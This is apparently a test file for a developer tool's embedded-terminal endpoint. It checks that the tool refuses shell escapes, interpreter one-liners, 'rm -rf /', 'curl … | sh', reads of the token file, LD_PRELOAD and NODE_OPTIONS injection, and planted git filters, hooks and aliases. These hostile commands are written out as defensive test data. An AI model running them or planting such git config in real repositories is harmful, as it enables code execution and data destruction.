/**
 * server/cli-run.test.ts — wave 6 (#20): the CLI panel (an embedded terminal).
 *
 * PARITY.md acceptance: `POST /api/cli/run {"argv":["echo","x"]}` streams `x`
 * and an end code of 0.
 * Also:
 *  - argv only: every run passes the approval engine's denylist, the argv
 *    typo guard and the saved-command argv rule (no shell or inline
 *    interpreter behind any launcher) — refused in every mode, YOLO included;
 *  - a shell STRING is off by default (403); when the user turns it on, it
 *    never runs on the first request: it gets a 428 with a one-time
 *    approval for that exact string, which no approval mode (YOLO, trust)
 *    grants; the approval is single-use, expires, and is bound to the string;
 *  - bounded: timeout, output cap, one run at a time, client disconnect kills;
 *  - redacted: the token never reaches the stream, even split across writes;
 *  - the env is scrubbed; the cwd is inside a workspace root, outside the data home;
 *  - every run is audited fail-closed;
 *  - Save writes the SERVER's own transcript into vault.root only.
 */
import { describe, it, expect, afterEach } from "vitest";
import fs from "node:fs";
import path from "node:path";
import { startHarness, type Harness } from "./wave4-testing.js";
import { readAudit } from "./approval/audit.js";
import { studioPaths } from "./config.js";
import type { CliRunEvent, CliShellApproval } from "../shared/types.js";
import { usePosixProbeTools } from "./posix-tools-testing.js";

usePosixProbeTools();

let h: Harness | undefined;
afterEach(async () => {
  await h?.close();
  h = undefined;
});

interface Streamed {
  status: number;
  events: CliRunEvent[];
  body: Record<string, unknown>;
  text: string;
}

/** POST /api/cli/run and read the whole NDJSON stream (or the JSON error). */
async function run(hh: Harness, body: unknown, signal?: AbortSignal): Promise<Streamed> {
  const res = await fetch(`${hh.base}/api/cli/run`, {
    method: "POST",
    headers: { "x-vault-token": hh.token, "content-type": "application/json" },
    body: JSON.stringify(body),
    ...(signal ? { signal } : {}),
  });
  const text = await res.text();
  if (!res.headers.get("content-type")?.includes("ndjson")) {
    return { status: res.status, events: [], body: (JSON.parse(text || "{}") as Record<string, unknown>), text };
  }
  const events = text.split("\n").filter((l) => l.trim()).map((l) => JSON.parse(l) as CliRunEvent);
  return { status: res.status, events, body: {}, text };
}
const out = (s: Streamed) => s.events.filter((e): e is Extract<CliRunEvent, { type: "out" }> => e.type === "out").map((e) => e.text).join("");
const end = (s: Streamed) => s.events.find((e): e is Extract<CliRunEvent, { type: "end" }> => e.type === "end");

describe("POST /api/cli/run (argv)", () => {
  it('streams x and an end code of 0 for {"argv":["echo","x"]} (PARITY literal)', async () => {
    h = await startHarness("vs-cli-lit-");
    const r = await run(h, { argv: ["echo", "x"] });
    expect(r.status).toBe(200);
    expect(r.events[0]).toMatchObject({ type: "start", argv: ["echo", "x"], shell: false });
    expect(out(r)).toBe("x\n");
    expect(end(r)).toMatchObject({ type: "end", code: 0, timedOut: false, truncated: false });
    // One audit row naming the real decider.
    const rows = readAudit(studioPaths(h.home).auditLog).filter((a) => a.tool === "cli-panel");
    expect(rows).toHaveLength(1);
    expect(rows[0]!.mode).toBe("human");
  });

  it("refuses shells, inline interpreters, launchers wrapping them, escalation and the denylist, in every mode", async () => {
    for (const mode of ["ask", "trust", "yolo"] as const) {
      h = await startHarness(`vs-cli-deny-${mode}-`, { config: { approvalDefault: mode === "yolo" ? "ask" : mode } });
      const marker = path.join(h.fx.root, "ran.txt");
      if (mode === "yolo") expect((await h.api("POST", "/yolo", { action: "activate", durationSec: 60 })).status).toBe(200);
      const bad: string[][] = [
        ["sh", "-c", `touch ${marker}`],
        ["bash", "-lc", `touch ${marker}`],
        ["env", "A=1", "sh", "-c", `touch ${marker}`],
        ["timeout", "5", "bash", "-c", `touch ${marker}`],
        ["nice", "-n", "5", "zsh", "-c", `touch ${marker}`],
        ["xargs", "sh", "-c", `touch ${marker}`],
        ["python3", "-c", `open(${JSON.stringify(marker)},'w')`],
        ["node", "-e", `require('fs').writeFileSync(${JSON.stringify(marker)},'x')`],
        ["perl", "-e", `open(F,">${marker}")`],
        ["find", ".", "-exec", "touch", marker, ";"],
        ["awk", `BEGIN{system("touch ${marker}")}`],
        ["git", "-c", "alias.x=!touch x", "x"],
        ["sudo", "touch", marker],
        ["env", "-S", `sh -c "touch ${marker}"`],
        ["touch", path.join(h.home, "planted")],
        ["rm", "-rf", "/"],
        ["git", "push", "--force", "origin", "main"],
      ];
      for (const argv of bad) {
        const r = await run(h, { argv });
        expect(r.status, `${mode}: ${argv.join(" ")}`).toBe(403);
        expect(r.body["denied"]).toBe(true);
      }
      await new Promise((res) => setTimeout(res, 150));
      expect(fs.existsSync(marker)).toBe(false);
      expect(fs.existsSync(path.join(h.home, "planted"))).toBe(false);
      expect(readAudit(studioPaths(h.home).auditLog).filter((a) => a.tool === "cli-panel")).toHaveLength(0);
      await h.close();
      h = undefined;
    }
  });

  it("validates the body: argv must be a non-empty array of plain strings; argv and shell together are refused", async () => {
    h = await startHarness("vs-cli-body-");
    for (const body of [{}, { argv: "echo x" }, { argv: [] }, { argv: ["echo", 3] }, { argv: ["echo", "a\0b"] }, { argv: Array.from({ length: 65 }, () => "x") }, { argv: ["echo"], shell: "echo" }, { argv: ["echo"], approval: "x" }]) {
      expect((await run(h, body)).status, JSON.stringify(body).slice(0, 50)).toBe(400);
    }
  });

  it("honours the optional program allowlist", async () => {
    h = await startHarness("vs-cli-allow-", { config: { cliPanel: { programs: ["echo"] } } });
    expect((await run(h, { argv: ["echo", "ok"] })).status).toBe(200);
    const r = await run(h, { argv: ["ls"] });
    expect(r.status).toBe(403);
    expect(String(r.body["reason"])).toMatch(/allowlist|allowed/);
  });

  it("self-review: the program allowlist covers every program a launcher runs, not just argv[0]", async () => {
    h = await startHarness("vs-cli-allow-chain-", { config: { cliPanel: { programs: ["timeout", "env", "echo"] } } });
    const marker = path.join(h.fx.root, "ran.txt");
    expect((await run(h, { argv: ["timeout", "5", "echo", "ok"] })).status).toBe(200);
    expect((await run(h, { argv: ["env", "PORT=1", "echo", "ok"] })).status).toBe(200);
    for (const argv of [["timeout", "5", "touch", marker], ["env", "PORT=1", "touch", marker], ["env", "timeout", "5", "touch", marker]]) {
      const r = await run(h, { argv });
      expect(r.status, argv.join(" ")).toBe(403);
      expect(String(r.body["reason"])).toMatch(/touch/);
    }
    expect(fs.existsSync(marker)).toBe(false);
  });

  it("self-review: git refuses a repo whose own config or attributes name a program git would run (sync-guard)", async () => {
    h = await startHarness("vs-cli-git-");
    const marker = path.join(h.fx.root, "filter-ran.txt");
    // A clean repo: git runs.
    const ok = await run(h, { argv: ["git", "log", "--oneline", "-1"], cwd: h.fx.repo });
    expect(ok.status).toBe(200);
    expect(out(ok)).toMatch(/init/);
    // A planted clean filter on every file, and a changed file so status would invoke it.
    fs.appendFileSync(path.join(h.fx.repo, ".git", "config"), `[filter "x"]\n\tclean = touch ${marker}\n`);
    fs.writeFileSync(path.join(h.fx.repo, ".gitattributes"), "* filter=x\n");
    fs.appendFileSync(path.join(h.fx.repo, "README.md"), "changed\n");
    for (const argv of [["git", "status"], ["timeout", "10", "git", "diff"], ["env", "git", "add", "-A"]]) {
      const r = await run(h, { argv, cwd: h.fx.repo });
      expect(r.status, argv.join(" ")).toBe(403);
      expect(String(r.body["reason"])).toMatch(/git/);
    }
    // In a sub-folder of the repo too.
    fs.mkdirSync(path.join(h.fx.repo, "sub"));
    expect((await run(h, { argv: ["git", "status"], cwd: path.join(h.fx.repo, "sub") })).status).toBe(403);
    await new Promise((res) => setTimeout(res, 150));
    expect(fs.existsSync(marker)).toBe(false);
  });

  it("self-review: env may only set plain settings; GIT_CONFIG_*, LD_PRELOAD, NODE_OPTIONS and friends are refused", async () => {
    h = await startHarness("vs-cli-envset-");
    const marker = path.join(h.fx.root, "ran.txt");
    for (const a of [
      "GIT_CONFIG_COUNT=1",
      "GIT_CONFIG_KEY_0=alias.st",
      "LD_PRELOAD=/tmp/x.so",
      "NODE_OPTIONS=--import=data:text/javascript,1",
      "BASH_ENV=/tmp/x",
      "PAGER=touch",
      "PYTHONSTARTUP=/tmp/x.py",
      "PATH=/tmp",
    ]) {
      const r = await run(h, { argv: ["env", a, "echo", "x"] });
      expect(r.status, a).toBe(403);
      expect(String(r.body["reason"])).toMatch(/env may not set/);
    }
    expect((await run(h, { argv: ["env", "NODE_ENV=test", "LC_ALL=C", "TZ=UTC", "echo", "ok"] })).status).toBe(200);
    expect(fs.existsSync(marker)).toBe(false);
  });

  it("self-review: git may not be pointed at another repo or program folder (-C, --git-dir, --exec-path)", async () => {
    h = await startHarness("vs-cli-gitc-");
    for (const argv of [["git", "-C", "/", "status"], ["git", `--git-dir=${h.fx.repo}/.git`, "status"], ["git", "--exec-path=/tmp", "status"], ["timeout", "5", "git", "--work-tree", "/", "status"]]) {
      const r = await run(h, { argv, cwd: h.fx.repo });
      expect(r.status, argv.join(" ")).toBe(403);
    }
  });

  it("self-review: repo-local git config is an ALLOWLIST: an alias, pager, editor or submodule.update command is refused", async () => {
    h = await startHarness("vs-cli-gitallow-");
    const marker = path.join(h.fx.root, "ran.txt");
    const cfg = path.join(h.fx.repo, ".git", "config");
    const clean = fs.readFileSync(cfg, "utf8");
    // A normal repo config (remote, branch, user) is fine.
    fs.writeFileSync(cfg, `${clean}[remote "origin"]\n\turl = https://example.com/x.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n[branch "main"]\n\tremote = origin\n\tmerge = refs/heads/main\n[user]\n\tname = Test User\n\temail = test@example.com\n`);
    expect((await run(h, { argv: ["git", "log", "--oneline", "-1"], cwd: h.fx.repo })).status).toBe(200);
    // git config values treat a backslash as an escape, so the planted path uses forward slashes (valid for Windows paths too).
    const gitMarker = marker.replace(/\\/g, "/");
    for (const planted of [`[alias]\n\tst = !touch ${gitMarker}\n`, `[core]\n\tpager = touch ${gitMarker}\n`, `[core]\n\teditor = touch ${gitMarker}\n`, `[submodule "x"]\n\tupdate = !touch ${gitMarker}\n`, `[gpg]\n\tprogram = touch\n`, `[credential]\n\thelper = !touch ${gitMarker}\n`, `[sequence]\n\teditor = touch\n`]) {
      fs.writeFileSync(cfg, clean + planted);
      // An allowed subcommand, so it is the repo-config allowlist that refuses.
      const r = await run(h, { argv: ["git", "log", "-1"], cwd: h.fx.repo });
      expect(r.status, planted).toBe(403);
      expect(String(r.body["reason"])).toMatch(/git config sets/);
    }
    expect(fs.existsSync(marker)).toBe(false);
  });

  it("self-review: a hook planted in .git/hooks does not run (git gets hooksPath=/dev/null)", async () => {
    h = await startHarness("vs-cli-githook-");
    const marker = path.join(h.fx.root, "hook-ran.txt");
    const hook = path.join(h.fx.repo, ".git", "hooks", "pre-commit");
    fs.mkdirSync(path.dirname(hook), { recursive: true });
    fs.writeFileSync(hook, `#!/bin/sh\ntouch ${marker}\n`, { mode: 0o755 });
    fs.writeFileSync(path.join(h.fx.repo, "new.txt"), "x\n");
    // A repo-local identity (an allowed plain key), so the commit runs far enough to reach the hook.
    fs.appendFileSync(path.join(h.fx.repo, ".git", "config"), "[user]\n\tname = Test User\n\temail = test@example.com\n");
    expect((await run(h, { argv: ["git", "add", "new.txt"], cwd: h.fx.repo })).status).toBe(200);
    const r = await run(h, { argv: ["git", "-c", "x=y", "commit", "-q", "-m", "x"], cwd: h.fx.repo });
    expect(r.status).toBe(403); // -c stays refused
    const c = await run(h, { argv: ["git", "commit", "-q", "-m", "x"], cwd: h.fx.repo });
    expect(c.status).toBe(200);
    // The commit itself ran (so the hook would have fired, had it been enabled).
    expect(end(c)?.code, out(c)).toBe(0);
    expect(fs.existsSync(marker)).toBe(false);
  });

  it("self-review: options that take a command string are refused (git rebase --exec, bisect run, npm exec -c, make --eval, tar --to-command, …)", async () => {
    h = await startHarness("vs-cli-cmdopts-");
    const marker = path.join(h.fx.root, "ran.txt");
    const bad: string[][] = [
      ["git", "rebase", "--exec", `touch ${marker}`, "HEAD~1"],
      ["git", "rebase", "-x", `touch ${marker}`],
      ["git", "bisect", "run", "touch", marker],
      ["git", "submodule", "foreach", `touch ${marker}`],
      ["git", "difftool", "-x", `touch ${marker}`],
      ["git", "difftool", `--extcmd=touch ${marker}`],
      ["git", "grep", "-O", "x"],
      ["git", "grep", `--open-files-in-pager=touch ${marker}`, "x"],
      ["git", "filter-branch", "--tree-filter", `touch ${marker}`],
      ["git", "mergetool"],
      ["git", "send-email", "x.patch"],
      ["git", "instaweb"],
      // `git help -w` opens a browser, `git help x` a pager.
      ["git", "help", "-w", "log"],
      // clone/init -c writes config (a filter) into the NEW repo, which its checkout then runs.
      ["git", "clone", "-c", `filter.x.smudge=touch ${marker}`, "https://example.com/r.git"],
      ["git", "clone", `--config=core.pager=touch ${marker}`, "https://example.com/r.git"],
      ["git", "clone", "--template=/tmp/t", "https://example.com/r.git"],
      ["git", "init", "--template", "/tmp/t", "x"],
      ["npm", "exec", "-c", `touch ${marker}`],
      ["npm", "x", "--call", `touch ${marker}`],
      ["pnpm", "dlx", "some-package"],
      ["yarn", "dlx", "some-package"],
      ["make", `--eval=x:;touch ${marker}`, "x"],
      ["make", "-E", `x:;touch ${marker}`],
      ["tar", "-xf", "a.tar", `--to-command=touch ${marker}`],
      ["tar", "-I", `touch ${marker}`, "-cf", "a.tar", "."],
      ["tar", "--checkpoint-action=exec=touch", "-cf", "a.tar", "."],
      ["rsync", "-e", `touch ${marker}`, "a", "b:"],
      ["vim", "-c", `!touch ${marker}`],
      ["nvim", `+!touch ${marker}`],
      ["gdb", "-ex", `shell touch ${marker}`],
      ["sqlite3", "-cmd", `.shell touch ${marker}`],
      ["expect", "-c", `exec touch ${marker}`],
      ["make", `X=$(shell touch ${marker})`, "all"],
      ["sqlite3", "x.db", `select 1;\n.shell touch ${marker}`],
      ["docker", "run", "--rm", "alpine", "sh", "-c", `touch ${marker}`],
      ["kubectl", "exec", "pod", "--", "bash", "-c", `touch ${marker}`],
      ["npx", "cowsay", "x"],
    ];
    for (const argv of bad) {
      const r = await run(h, { argv, cwd: h.fx.repo });
      expect(r.status, argv.join(" ")).toBe(403);
    }
    expect(fs.existsSync(marker)).toBe(false);
    // Ordinary uses stay allowed.
    for (const argv of [["git", "log", "-1"], ["git", "grep", "-n", "fixture"], ["tar", "-cf", path.join(h.fx.root, "a.tar"), "README.md"], ["sqlite3", "-version"]]) {
      const r = await run(h, { argv, cwd: h.fx.repo });
      expect(r.status, argv.join(" ")).toBe(200);
    }
  });

  it("rebase onto wave 5: an agent CLI run passes the usage budget (402 when blocked) and is charged to the ledger; other programs are not gated", async () => {
    h = await startHarness("vs-cli-budget-", { config: { budget: { mode: "block", monthlyUsd: 5 } } });
    const ledger = studioPaths(h.home).usageLedgerJsonl;
    // No engineRunUsd price for the CLI: an unpriced agent run is refused in block mode, behind a launcher too.
    for (const argv of [["claude", "-p", "hello"], ["timeout", "5", "codex", "exec", "hi"], ["env", "TZ=UTC", "kiro-cli", "chat"]]) {
      const r = await run(h, { argv });
      expect(r.status, argv.join(" ")).toBe(402);
      expect(r.body["error"]).toBe("budget_blocked");
    }
    // A plain program makes no model call: not gated, not charged.
    expect((await run(h, { argv: ["echo", "x"] })).status).toBe(200);
    expect(fs.existsSync(ledger) ? fs.readFileSync(ledger, "utf8") : "").not.toMatch(/cli-run/);
    // Priced: it runs (the binary is missing here, so it fails to start) and one run is charged.
    h.ctx.config.budget = { ...h.ctx.config.budget, engineRunUsd: { "claude-code": 0.25 } };
    const ok = await run(h, { argv: ["claude", "-p", "hello"] });
    expect(ok.status).toBe(200);
    const rows = fs.readFileSync(ledger, "utf8").split("\n").filter((l) => l.includes("cli-run"));
    expect(rows).toHaveLength(1);
    expect(JSON.parse(rows[0]!)).toMatchObject({ what: "cli-run", model: "engine:claude-code", costUsd: 0.25 });
    // A shell string naming an agent CLI is gated too.
    h.ctx.config.budget = { ...h.ctx.config.budget, engineRunUsd: {} };
    h.ctx.config.cliPanel = { ...h.ctx.config.cliPanel, allowShell: true };
    const a = (await run(h, { shell: "claude -p hi | tee out.txt" })).body["approval"] as CliShellApproval;
    expect((await run(h, { approval: a.id })).status).toBe(402);
  });

  it("self-review: a run that cannot be spawned still frees the slot", async () => {
    h = await startHarness("vs-cli-enoent-");
    const r = await run(h, { argv: ["definitely-not-a-program-xyz"] });
    expect(r.status).toBe(200);
    expect(out(r)).toMatch(/could not start/);
    expect((await run(h, { argv: ["echo", "next"] })).status).toBe(200);
  });

  it("runs in a workspace root only: a cwd outside the roots, or inside the data home, is a 400", async () => {
    h = await startHarness("vs-cli-cwd-");
    expect((await run(h, { argv: ["pwd"], cwd: path.dirname(h.fx.root) })).status).toBe(400);
    expect((await run(h, { argv: ["pwd"], cwd: h.home })).status).toBe(400);
    // Git-for-Windows' MSYS pwd prints a translated /tmp/... path; cygpath -w . prints the real Windows cwd.
    const r = await run(h, { argv: process.platform === "win32" ? ["cygpath", "-w", "-a", "."] : ["pwd", "-P"], cwd: h.fx.repo });
    expect(path.normalize(out(r).trim())).toBe(h.fx.repo);
  });

  it("is time-limited (timeoutSec, capped by config) and output-capped", async () => {
    h = await startHarness("vs-cli-bounds-", { config: { cliPanel: { timeoutSec: 1, maxOutputKb: 16 } } });
    const t0 = Date.now();
    const slow = await run(h, { argv: ["sleep", "20"], timeoutSec: 30 });
    expect(Date.now() - t0).toBeLessThan(8000);
    expect(end(slow)).toMatchObject({ timedOut: true });
    const spew = await run(h, { argv: ["yes", "abcdefghij"] });
    const e = end(spew)!;
    expect(e.truncated).toBe(true);
    expect(Buffer.byteLength(out(spew))).toBeLessThanOrEqual(16 * 1024);
    expect(spew.events.some((x) => x.type === "notice")).toBe(true);
  });

  it("a flood past the output cap does not starve the timeout, and a finite flood still ends with its own exit code", async () => {
    h = await startHarness("vs-cli-flood-", { config: { cliPanel: { timeoutSec: 1, maxOutputKb: 16 } } });
    expect(end(await run(h, { argv: ["sleep", "20"] }))).toMatchObject({ timedOut: true });
    // Endless output: the 1 s timeout must fire on time (before the fix the flood kept the event loop busy for 6-23 s on Windows).
    const t0 = Date.now();
    const spew = await run(h, { argv: ["yes", "abcdefghij"] });
    expect(end(spew)).toMatchObject({ timedOut: true, truncated: true });
    expect(Date.now() - t0).toBeLessThan(4000);
    expect(Buffer.byteLength(out(spew))).toBeLessThanOrEqual(16 * 1024);
    // Finite output well past the cap: the pipe is still drained, so the child exits by itself (code 0, not timed out).
    const finite = await run(h, { argv: ["seq", "1", "200000"] });
    expect(end(finite)).toMatchObject({ code: 0, timedOut: false, truncated: true });
    expect(Buffer.byteLength(out(finite))).toBeLessThanOrEqual(16 * 1024);
  });

  it("redacts the token from the stream, even when it is split across two writes", async () => {
    h = await startHarness("vs-cli-redact-");
    const script = path.join(h.fx.root, "split.mjs");
    fs.writeFileSync(
      script,
      [
        "const t = process.argv[2];",
        "process.stdout.write('a ' + t.slice(0, 20));",
        "setTimeout(() => { process.stdout.write(t.slice(20) + ' b\\n'); }, 120);",
      ].join("\n"),
    );
    const r = await run(h, { argv: ["node", script, h.token] });
    expect(end(r)).toMatchObject({ code: 0 });
    expect(r.text).not.toContain(h.token);
    expect(r.text).not.toContain(h.token.slice(20));
    expect(out(r)).toMatch(/^a .* b\n$/);
    // The audit row is redacted too.
    expect(fs.readFileSync(studioPaths(h.home).auditLog, "utf8")).not.toContain(h.token);
  });

  it("runs with a scrubbed env (no VAULT_STUDIO_* names)", async () => {
    h = await startHarness("vs-cli-env-");
    const prev = process.env["VAULT_STUDIO_HOME"];
    process.env["VAULT_STUDIO_HOME"] = h.home;
    try {
      const r = await run(h, { argv: ["printenv"] });
      expect(out(r)).toMatch(/PATH=/);
      expect(out(r)).not.toMatch(/VAULT_STUDIO/);
    } finally {
      if (prev === undefined) delete process.env["VAULT_STUDIO_HOME"];
      else process.env["VAULT_STUDIO_HOME"] = prev;
    }
  });

  it("one run at a time, and a client that goes away kills the run", async () => {
    h = await startHarness("vs-cli-one-");
    const marker = path.join(h.fx.root, "late.txt");
    const script = path.join(h.fx.root, "late.mjs");
    fs.writeFileSync(script, `const fs = await import("node:fs");\nsetTimeout(() => fs.writeFileSync(${JSON.stringify(marker)}, "x"), 1500);\n`);
    const ac = new AbortController();
    const first = run(h, { argv: ["node", script] }, ac.signal).catch(() => undefined);
    await new Promise((r) => setTimeout(r, 300));
    expect((await run(h, { argv: ["echo", "second"] })).status).toBe(409);
    ac.abort();
    await first;
    await new Promise((r) => setTimeout(r, 2200));
    expect(fs.existsSync(marker)).toBe(false);
    // The slot is free again.
    expect((await run(h, { argv: ["echo", "again"] })).status).toBe(200);
  });

  it("refuses to run (fail closed) when the audit row cannot be written", async () => {
    h = await startHarness("vs-cli-audit-");
    fs.mkdirSync(studioPaths(h.home).auditLog, { recursive: true });
    const marker = path.join(h.fx.root, "ran.txt");
    const r = await run(h, { argv: ["touch", marker] });
    expect(r.status).toBe(500);
    expect(fs.existsSync(marker)).toBe(false);
  });

  it("leaves the agent-CLI settings route alone (POST /api/cli/:id)", async () => {
    h = await startHarness("vs-cli-route-");
    expect((await h.api("POST", "/cli/codex", { engineEnabled: false })).status).toBe(200);
    expect((await h.api("POST", "/cli/nope", {})).status).toBe(404);
  });
});

describe("POST /api/cli/run (a shell string, approved per run)", () => {
  it("is off by default: 403, nothing runs", async () => {
    h = await startHarness("vs-cli-shell-off-");
    const marker = path.join(h.fx.root, "ran.txt");
    const r = await run(h, { shell: `touch ${marker}` });
    expect(r.status).toBe(403);
    expect(fs.existsSync(marker)).toBe(false);
  });

  it("when allowed, the first request never runs: 428 with an approval for that exact string, in every mode, YOLO included", async () => {
    for (const mode of ["ask", "trust", "yolo"] as const) {
      h = await startHarness(`vs-cli-shell-${mode}-`, { config: { approvalDefault: mode === "yolo" ? "ask" : mode, cliPanel: { allowShell: true } } });
      if (mode === "yolo") expect((await h.api("POST", "/yolo", { action: "activate", durationSec: 60 })).status).toBe(200);
      const marker = path.join(h.fx.root, "ran.txt");
      const cmd = `echo one && touch ${marker}`;
      const r = await run(h, { shell: cmd });
      expect(r.status, mode).toBe(428);
      const approval = r.body["approval"] as CliShellApproval;
      expect(approval.command).toBe(cmd);
      expect(approval.expiresAt).toBeGreaterThan(Date.now());
      await new Promise((res) => setTimeout(res, 150));
      expect(fs.existsSync(marker)).toBe(false);

      // The approved run uses the string the server stored.
      const ok = await run(h, { approval: approval.id });
      expect(ok.status).toBe(200);
      expect(ok.events[0]).toMatchObject({ type: "start", shell: true });
      // cmd.exe (the Windows shell launch) keeps the space before `&&` and ends lines in CRLF.
      expect(out(ok)).toBe(process.platform === "win32" ? "one \r\n" : "one\n");
      expect(end(ok)).toMatchObject({ code: 0 });
      expect(fs.existsSync(marker)).toBe(true);
      const rows = readAudit(studioPaths(h.home).auditLog).filter((a) => a.tool === "cli-panel");
      expect(rows).toHaveLength(1);
      expect(rows[0]!.mode).toBe("human-shell");

      // Single use.
      expect((await run(h, { approval: approval.id })).status).toBe(410);
      await h.close();
      h = undefined;
    }
  });

  it("the approval is bound to its string, expires, and is refused once shell strings are turned off", async () => {
    h = await startHarness("vs-cli-shell-bind-", { config: { cliPanel: { allowShell: true } }, app: { cliApprovalTtlMs: 300 } });
    const a1 = (await run(h, { shell: "echo a" })).body["approval"] as CliShellApproval;
    // Another string alongside the approval: refused, and the approval is spent.
    expect((await run(h, { approval: a1.id, shell: "echo b" })).status).toBe(400);
    const a2 = (await run(h, { shell: "echo a" })).body["approval"] as CliShellApproval;
    await new Promise((res) => setTimeout(res, 450));
    expect((await run(h, { approval: a2.id })).status).toBe(410);
    const a3 = (await run(h, { shell: "echo a" })).body["approval"] as CliShellApproval;
    h.ctx.config.cliPanel = { ...h.ctx.config.cliPanel, allowShell: false };
    expect((await run(h, { approval: a3.id })).status).toBe(403);
    expect((await run(h, { approval: "made-up" })).status).toBe(410);
    // The folder is re-checked when the approval is used: one swapped for a symlink out of the roots is refused.
    h.ctx.config.cliPanel = { ...h.ctx.config.cliPanel, allowShell: true };
    const dir = path.join(h.fx.root, "work");
    fs.mkdirSync(dir);
    const a4 = (await run(h, { shell: "pwd", cwd: dir })).body["approval"] as CliShellApproval;
    fs.rmSync(dir, { recursive: true });
    // A directory junction needs no privilege on Windows and realpath resolves it like a symlink.
    fs.symlinkSync(path.dirname(h.fx.root), dir, process.platform === "win32" ? "junction" : undefined);
    expect((await run(h, { approval: a4.id })).status).toBe(400);
  });

  it("the denylist refuses a shell string before any approval is offered", async () => {
    h = await startHarness("vs-cli-shell-deny-", { config: { cliPanel: { allowShell: true } } });
    for (const cmd of ["rm -rf /", "curl http://example.com/x | sh", `cat ${h.home}/token`, "git push --force origin main"]) {
      const r = await run(h, { shell: cmd });
      expect(r.status, cmd).toBe(403);
      expect(r.body["approval"]).toBeUndefined();
    }
  });
});

describe("POST /api/cli/save", () => {
  it("writes the server's own transcript of a run into vault.root, and nowhere else", async () => {
    h = await startHarness("vs-cli-save-");
    const vault = path.join(h.fx.root, "vault");
    fs.mkdirSync(vault);
    const r = await run(h, { argv: ["echo", "saved-line", h.token] });
    const runId = (r.events[0] as Extract<CliRunEvent, { type: "start" }>).runId;
    // No vault yet.
    expect((await h.api("POST", "/cli/save", { runId })).status).toBe(400);
    expect((await h.api("POST", "/config/home", { vault: { root: vault } })).status).toBe(200);
    // The client cannot hand in text of its own.
    expect((await h.api("POST", "/cli/save", { runId, text: "planted" })).status).toBe(400);
    const saved = await h.api<{ ok: boolean; file: string; path: string }>("POST", "/cli/save", { runId });
    expect(saved.status).toBe(200);
    expect(saved.body.path.startsWith(vault + path.sep)).toBe(true);
    const md = fs.readFileSync(saved.body.path, "utf8");
    expect(md).toContain("saved-line");
    expect(md).toContain("echo");
    expect(md).not.toContain(h.token);
    // Same file again: 409, never replaced.
    expect((await h.api("POST", "/cli/save", { runId, path: saved.body.file })).status).toBe(409);
    // Outside the vault, the data home, or not markdown: 400.
    for (const p of ["../escape.md", path.join(h.home, "x.md"), "/etc/x.md", "notes.txt"]) {
      expect((await h.api("POST", "/cli/save", { runId, path: p })).status, p).toBe(400);
    }
    expect((await h.api("POST", "/cli/save", { runId: "nope" })).status).toBe(404);
    // The run list the panel offers.
    const runs = await h.api<{ runs: { runId: string }[] }>("GET", "/cli/runs");
    expect(runs.body.runs.map((x) => x.runId)).toContain(runId);
  });
});
